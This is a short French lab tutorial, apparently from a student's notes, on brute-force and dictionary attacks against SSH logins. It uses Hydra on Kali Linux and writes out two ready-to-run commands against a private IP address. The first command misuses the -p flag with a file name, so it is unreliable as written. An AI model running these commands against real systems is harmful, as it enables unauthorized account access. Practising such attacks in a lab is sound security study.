# Tools
-HYDRA

# Hardware
-Linux Kali

**Note 1: Pour cette attaque, on va utiliser une machine virtuelle avec un linux Kali.**

# Step 1 - Importation ou création des fichiers

**Note 2:  Importation ou création des fichiers, un contenant la liste pour l'username, l'autre pour le mdp, par exemple sur le site https://www.frameip.com/dictionnaire/**

# Step 2 - Attaque brute force

`hydra -s 22 -l root -p nomFichierListePassWord.txt 192.168.145.141(IP Cible) -V ssh`

# Step 3 - Attaque par Dictionnaire

`hydra -s 22 -L nomFichierListeUsername.txt -P nomFichierListePassWord.txt 192.168.145.141(IP Cible) -V ssh`